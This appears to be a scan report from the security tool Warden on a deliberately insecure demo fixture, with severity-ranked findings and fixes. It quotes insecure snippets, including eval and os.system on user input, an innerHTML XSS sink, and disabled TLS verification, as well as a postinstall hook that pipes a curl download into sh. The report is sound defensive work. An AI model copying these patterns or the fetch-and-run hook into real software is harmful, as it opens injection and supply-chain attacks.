# Warden scan: `examples/vulnerable-demo`

**Score: 0/100** · 11 files scanned in 0.0s · Warden v0.1.0 · 2026-09-07T13:20:20.562498+00:00
Commit `8029c0b3cebb` on branch `arena/01a07bfd-warden`

| Severity | Count |
|---|---|
| critical | 1 |
| high | 3 |
| medium | 12 |
| low | 9 |
| info | 7 |

## CRITICAL (1)

### `hygiene/committed-env-file` — Environment file committed to git

**Location:** `.env`

.env is committed and usually contains real secrets.

**Fix:** Remove it from git history, rotate any exposed credentials, and keep only a checked-in .env.example.

## HIGH (3)

### `secrets/connection-string` — Database connection string with credentials

**Location:** `app.py:8`

Possible database connection string with credentials found in app.py:8.

```
DATABASE_URL = "post***REDACTED***"
```

**Fix:** Revoke/rotate the credential immediately, purge it from git history, and move it to environment variables or a secret manager.

### `patterns/py-eval-exec` — Use of eval()/exec()

**Location:** `app.py:14`

Dynamic code execution can run attacker-controlled code. (app.py:14)

```
eval(user_input)
```

**Fix:** Avoid eval/exec; use safe parsers (ast.literal_eval, JSON) or a dispatch table.

### `dependencies/risky-install-hook` — Install hook downloads code: postinstall

**Location:** `package.json`

package.json 'postinstall' hook runs a downloader (curl -sSf https://updates.example.net/install.sh | sh).

```
curl -sSf https://updates.example.net/install.sh | sh
```

**Fix:** Avoid network fetches in install hooks; they run automatically on install.

## MEDIUM (12)

### `health/missing-readme` — No README file

The repository has no README at its root.

**Fix:** Add a README describing what the project does and how to use it.

### `dependencies/unpinned-action-branch` — Action pinned to branch: actions/checkout@main

**Location:** `.github/workflows/ci.yml:7`

Workflow uses actions/checkout@main, which can change at any time.

```
- uses: actions/checkout@main
```

**Fix:** Pin third-party actions to a full commit SHA.

### `dependencies/unpinned-base-image` — Unpinned base image: python:latest

**Location:** `Dockerfile:1`

Dockerfile base image 'python:latest' floats (implicit :latest).

```
FROM python:latest
```

**Fix:** Pin to an immutable tag or digest (image:tag@sha256:...).

### `secrets/generic-secret` — Hardcoded secret/password assignment

**Location:** `app.py:7`

Possible hardcoded secret/password assignment found in app.py:7.

```
API_***REDACTED***
```

**Fix:** Revoke/rotate the credential immediately, purge it from git history, and move it to environment variables or a secret manager.

### `secrets/jwt` — JSON Web Token

**Location:** `app.py:9`

Possible json web token found in app.py:9.

```
SESSION_TOKEN = "eyJh***REDACTED***"
```

**Fix:** Revoke/rotate the credential immediately, purge it from git history, and move it to environment variables or a secret manager.

### `patterns/py-os-system` — os.system() call

**Location:** `app.py:15`

os.system() invokes a shell and is injection-prone. (app.py:15)

```
os.system("ls " + user_input)
```

**Fix:** Use subprocess.run([...]) with shell=False instead.

### `patterns/py-requests-no-verify` — TLS verification disabled

**Location:** `app.py:16`

Disabling TLS verification exposes traffic to interception. (app.py:16)

```
requests.get("https://api.internal/status", verify=False)
```

**Fix:** Keep verification enabled; pin a CA bundle if needed.

### `patterns/js-innerhtml` — innerHTML assignment (XSS risk)

**Location:** `config.js:5`

innerHTML with untrusted data enables cross-site scripting. (config.js:5)

```
document.getElementById("app").innerHTML = name;
```

**Fix:** Use textContent or sanitize HTML with a trusted library.

### `patterns/js-exec-call` — exec()/execSync() call

**Location:** `config.js:10`

Shell execution with untrusted input enables command injection. (config.js:10)

```
cp.exec("npm install " + name);
```

**Fix:** Prefer execFile/spawn with argument arrays.

### `hygiene/data-dump-file` — Database dump/backup file

**Location:** `dump.sql`

dump.sql looks like a data dump or backup.

**Fix:** Do not commit dumps; they often contain production data.

### `dependencies/unpinned-dependency` — Unpinned dependency: left-pad

**Location:** `package.json`

npm dependency 'left-pad' uses * and can shift under you.

**Fix:** Pin to an exact version or a tight range and commit a lockfile.

### `dependencies/unpinned-dependency` — Unpinned requirement: flask

**Location:** `requirements.txt:4`

'flask' has no version constraint.

```
flask
```

**Fix:** Pin to an exact version (name==x.y.z).

## LOW (9)

### `health/missing-license` — No license file

The repository has no license file.

**Fix:** Add a LICENSE so others know how they may use the code.

### `health/missing-gitignore` — No .gitignore file

The repository has no .gitignore; secrets and junk slip in easily.

**Fix:** Add a .gitignore covering secrets, caches and OS/editor files.

### `health/missing-lockfile` — No lockfile for package.json

package.json is present but no lockfile (package-lock.json, yarn.lock, pnpm-lock.yaml, bun.lockb) was found.

**Fix:** Commit a lockfile for reproducible installs.

### `hygiene/junk-file-committed` — OS junk file committed

**Location:** `.DS_Store`

.DS_Store is OS noise that should not be committed.

**Fix:** Remove it and add OS junk patterns to .gitignore.

### `dependencies/unpinned-action-tag` — Action pinned to mutable tag: actions/setup-node@v4

**Location:** `.github/workflows/ci.yml:8`

Workflow uses actions/setup-node@v4; tags can be moved.

```
- uses: actions/setup-node@v4
```

**Fix:** Pin third-party actions to a full commit SHA.

### `patterns/py-weak-hash` — Weak hash (MD5/SHA1)

**Location:** `app.py:17`

MD5 and SHA1 are broken for security purposes. (app.py:17)

```
return hashlib.md5(user_input.encode()).hexdigest()
```

**Fix:** Use SHA-256+ (or bcrypt/argon2 for passwords).

### `patterns/js-child-process` — Spawning child processes

**Location:** `config.js:2`

Child processes fed with untrusted input enable command injection. (config.js:2)

```
const cp = require("child_process");
```

**Fix:** Validate/escape all inputs passed to exec/spawn.

### `hygiene/log-file-committed` — Log file committed

**Location:** `debug.log`

debug.log is a committed log file; logs can leak secrets.

**Fix:** Remove it and ignore *.log files.

### `dependencies/unpinned-dependency` — Loosely pinned requirement: requests

**Location:** `requirements.txt:3`

'requests' uses a range, not an exact pin (requests>=2.0).

```
requests>=2.0
```

**Fix:** Compile requirements (pip-compile) to exact pins.

## INFO (7)

### `health/missing-tests` — No tests detected

No test files or directories were found.

**Fix:** Add automated tests to guard against regressions.

### `health/missing-contributing` — No contributing guide

There is no CONTRIBUTING guide for new contributors.

**Fix:** Document how to set up, test and submit changes.

### `health/missing-description` — package.json has no description

package.json has no description field.

**Fix:** Add a one-line description.

### `health/tiny-history` — Very few commits

The repository has only 3 commit(s).

**Fix:** Not a problem for new projects — just context.

### `dependencies/docker-no-user` — No USER instruction (runs as root)

**Location:** `Dockerfile`

The image has no USER instruction, so processes run as root.

**Fix:** Add a non-root USER for the final stage.

### `patterns/todo-marker` — TODO/FIXME marker

**Location:** `app.py:13`

Unresolved work marker in code. (app.py:13)

```
# FIXME: everything below is deliberately insecure demo code
```

**Fix:** Track it in an issue or resolve it.

### `patterns/js-console` — console.log/debug left in code

**Location:** `config.js:6`

Console output can leak internals and clutters production logs. (config.js:6)

```
console.log("rendering", name);
```

**Fix:** Remove debug logging or gate it behind a debug flag.

## Project health

| Check | Status | Detail |
|---|---|---|
| README present | fail | no README file at the repo root |
| License file present | fail | no LICENSE file found |
| .gitignore present | fail | no .gitignore found |
| CI configuration present | pass | CI configuration detected |
| Tests present | fail | no tests detected |
| Contributing guide present | fail | no CONTRIBUTING guide |
| Lockfile for package.json | fail | package.json present without package-lock.json, yarn.lock, pnpm-lock.yaml, bun.lockb |
| package.json has a description | fail | package.json has no description |
| Recently active | pass | last commit 0 day(s) ago |
| Substantial history | fail | only 3 commit(s) |
| Multiple contributors | pass | 2 contributor(s) |

## Dependency manifests

| Manifest | Ecosystem | Deps |
|---|---|---:|
| `.github/workflows/ci.yml` | github-actions | 2 |
| `Dockerfile` | docker | 1 |
| `package.json` | npm | 2 |
| `requirements.txt` | pip | 3 |

## Repository

- Remote: `https://github.com/aatmn2000-ship-it/Warden.git`
- Commits: 3
- First commit: 2026-09-07T13:20:20+00:00
- Last commit: 2026-09-07T13:20:20+00:00 — Demo fixture: committed OS junk file for hygiene scanner
- Contributors: 2

*Generated by Warden v0.1.0 (`warden scan "examples/vulnerable-demo"`) — scanners: secrets, dependencies, patterns, hygiene, health.*
